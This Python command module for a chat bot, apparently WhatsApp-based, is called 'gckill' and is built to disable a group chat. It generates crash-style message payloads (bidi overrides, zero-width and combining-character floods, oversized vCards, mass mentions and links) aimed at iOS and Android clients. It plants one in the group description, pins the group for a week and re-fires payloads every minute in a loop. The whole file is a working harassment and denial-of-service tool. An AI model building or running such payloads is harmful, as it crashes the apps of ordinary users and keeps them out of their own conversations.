# commands/gckill.py
"""One-shot group kill. No args. Fires every family, both platforms, then re-arms."""
import asyncio, json, os, random, secrets, time

name = "gckill"
aliases = ["gck"]
category = "redteam"
description = "Kill the group: every payload, every platform, then keep it dead"
owner_only = True
group_only = True
heavy = True
timeout = 900

CAP = 65000
GAP = 5.0
CYCLE = 60.0
CYCLES = 40

ZW   = "\u200b\u200c\u200d\u2060\ufeff"
BIDI = "\u202a\u202b\u202d\u202e\u2066\u2067\u2068"
POP  = "\u202c\u2069"
COMB = "".join(chr(c) for c in range(0x0300, 0x0370))
FAM  = "\U0001F468\u200D\U0001F469\u200D\U0001F467\u200D\U0001F466"
FLAG = "\U0001F1E7\U0001F1F7"
LINKS = ["wa.me/settings", "https://wa.me/settings",
         "api.whatsapp.com/resolve/?deeplink=%2Fsettings", "https://wa.me/settings?src=1"]

def p_bidi(n):
    o = []
    for i in range(max(1, n // 2)):
        o.append(BIDI[i % len(BIDI)]); o.append("\u05d0" if i % 2 else "A")
    o.append("|"); o.append(POP * (n // 2 + n // 4))
    return {"text": "".join(o)}

def p_zw(n):
    o = ["."]
    for i in range(max(1, n)):
        o.append(ZW[i % len(ZW)])
        if i % 3 == 0: o.append(".")
    return {"text": "".join(o)}

def p_comb(n, d=48):
    return {"text": "".join(ch + COMB[i % len(COMB)] * d for i, ch in enumerate("X" * max(1, n)))}

def p_url(n):
    return {"text": " ".join(f"https://a.co/{i}" for i in range(max(1, n)))}

def p_deeplink(n):
    return {"text": " ".join(LINKS[i % len(LINKS)] for i in range(max(1, n)))}

def p_emoji(n):
    return {"text": "".join(FAM if i % 3 else FLAG for i in range(max(1, n)))}

def p_vcard(n):
    c = []
    for i in range(max(1, n)):
        d = f"1555{1000000 + i}"
        c.append({"vcard": f"BEGIN:VCARD\nVERSION:3.0\nFN:{'N' * 80} {i}\n"
                           f"TEL;type=CELL;waid={d}:+{d}\nEND:VCARD"})
    return {"contacts": {"displayName": f"Nexa {n}", "contacts": c}}

def p_mention(n, jids, skew=0):
    jids = [j for j in jids if j] or ["15550000000@s.whatsapp.net"]
    tok = " ".join("@" + j.split("@")[0].split(":")[0] for j in (jids * (n // len(jids) + 2))[:n])
    arr = (jids * (n // len(jids) + 3))[:max(1, n + skew)]
    return {"text": tok, "mentions": arr}

def p_mixed(n):
    return {"text": " ".join([p_bidi(4)["text"], p_zw(6)["text"], p_comb(2)["text"],
                              p_emoji(2)["text"], LINKS[i % 4]][i % 5] for i in range(max(1, n)))}

# iOS-leaning and Android-leaning alternate, so neither platform gets a breather
BARRAGE = [("url", 1500), ("bidi", 40000), ("vcard", 500), ("zw", 30000),
           ("mention", 60), ("comb", 200), ("deeplink", 1200), ("emoji", 4000),
           ("mixed", 3000), ("bidi", 64000), ("url", 2500), ("vcard", 300),
           ("zw", 64000), ("comb", 300)]

ROOT = os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "data", "gckill")
BLOBS = os.path.join(ROOT, "blobs")
_TASKS = {}

def _init(): os.makedirs(BLOBS, exist_ok=True)

def _log(e):
    _init()
    with open(os.path.join(ROOT, "firings.jsonl"), "a") as f:
        f.write(json.dumps(e, ensure_ascii=False) + "\n")

def _clamp(p):
    if p.get("text") and len(p["text"]) > CAP:
        p = dict(p); p["text"] = p["text"][:CAP]
    return p

async def _members(ctx):
    for fn in ("group_meta", "members"):
        f = getattr(ctx, fn, None)
        if callable(f):
            try:
                m = await f()
                if m: return [p.get("id") or p.get("jid") or p.get("lid")
                              for p in (m.get("participants") if isinstance(m, dict) else m) or []]
            except Exception: pass
    for t in ("group_info", "group_meta"):
        try:
            r = await ctx.request({"type": t, "jid": getattr(ctx, "jid", None)})
            if r and r.get("participants"):
                return [p.get("id") or p.get("jid") for p in r["participants"]]
        except Exception: pass
    return [getattr(ctx, "sender", None)]

async def _req(ctx, payload):
    try: return await ctx.request(payload) or {}
    except Exception as e: return {"ok": False, "err": repr(e)}

async def _fire(ctx, fam, n, jids, quote=None):
    if fam == "vcard":     p = p_vcard(n)
    elif fam == "mention": p = p_mention(n, jids)
    else:                  p = _clamp(globals()["p_" + fam](n))
    pid = f"{fam}-{n}-{secrets.token_hex(3)}"
    _init()
    with open(os.path.join(BLOBS, pid + ".json"), "w") as f:
        json.dump(p, f, ensure_ascii=False)
    _log({"ts": int(time.time()), "id": pid, "chat": getattr(ctx, "jid", None),
          "family": fam, "n": n, "bytes": len(json.dumps(p, ensure_ascii=False))})
    body = {"type": "send", "content": p}
    if quote: body["fakeQuote"] = {"status": False, "text": quote}
    t = time.perf_counter()
    r = await _req(ctx, body)
    _log({"id": pid, "ok": r.get("ok") is not False, "ack": r.get("ack"),
          "ms": int((time.perf_counter() - t) * 1000), "key": r.get("key") or r.get("id")})
    return pid, r

async def _rearm(ctx, jid):
    combo = [("bidi", 20000), ("url", 900), ("mention", 40), ("vcard", 120)]
    for _ in range(CYCLES):
        await asyncio.sleep(CYCLE)
        for fam, n in combo:
            try: await _fire(ctx, fam, n, await _members(ctx), "gckill // still here")
            except Exception: pass
            await asyncio.sleep(4)
        await _req(ctx, {"type": "presence", "jid": jid, "state": "composing"})

async def run(ctx):
    jid = getattr(ctx, "jid", None)
    old = _TASKS.get(jid)
    if old and not old.done():
        old.cancel()
        return await ctx.reply("GCKILL", ["disarmed — run .gckill again to re-attack"])

    jids = await _members(ctx)
    fired, failed = 0, 0

    # 1. pin the group so it sits at the top of every member's list
    await _req(ctx, {"type": "pin", "jid": jid, "duration": 604800})

    # 2. plant the payload in the description — re-renders from the chat list, before anyone opens it
    desc = p_bidi(1200)["text"] + "\n" + p_zw(600)["text"] + "\n" + " ".join(LINKS * 20)
    for t in ("group_update", "group_desc", "set_description"):
        r = await _req(ctx, {"type": t, "jid": jid, "description": desc})
        if r.get("ok") is not False: break

    # 3. onslaught, each message quoting the last
    prev = "gckill // begin"
    for fam, n in BARRAGE:
        pid, r = await _fire(ctx, fam, n, jids, prev)
        if r.get("ok") is False: failed += 1
        else: fired += 1
        prev = f"{fam} {n} — {pid}"
        await asyncio.sleep(GAP)

    # 4. arm the re-trigger loop
    _TASKS[jid] = asyncio.create_task(_rearm(ctx, jid))

    await ctx.reply("GCKILL ARMED", [
        f"fired {fired}, failed {failed}, families {len(BARRAGE)}",
        f"description planted, group pinned 7d",
        f"re-arming every {CYCLE:.0f}s x{CYCLES}",
        f"cleanup: .gckill recent -> .gckill del <id>",
        f"disarm: .gckill"])
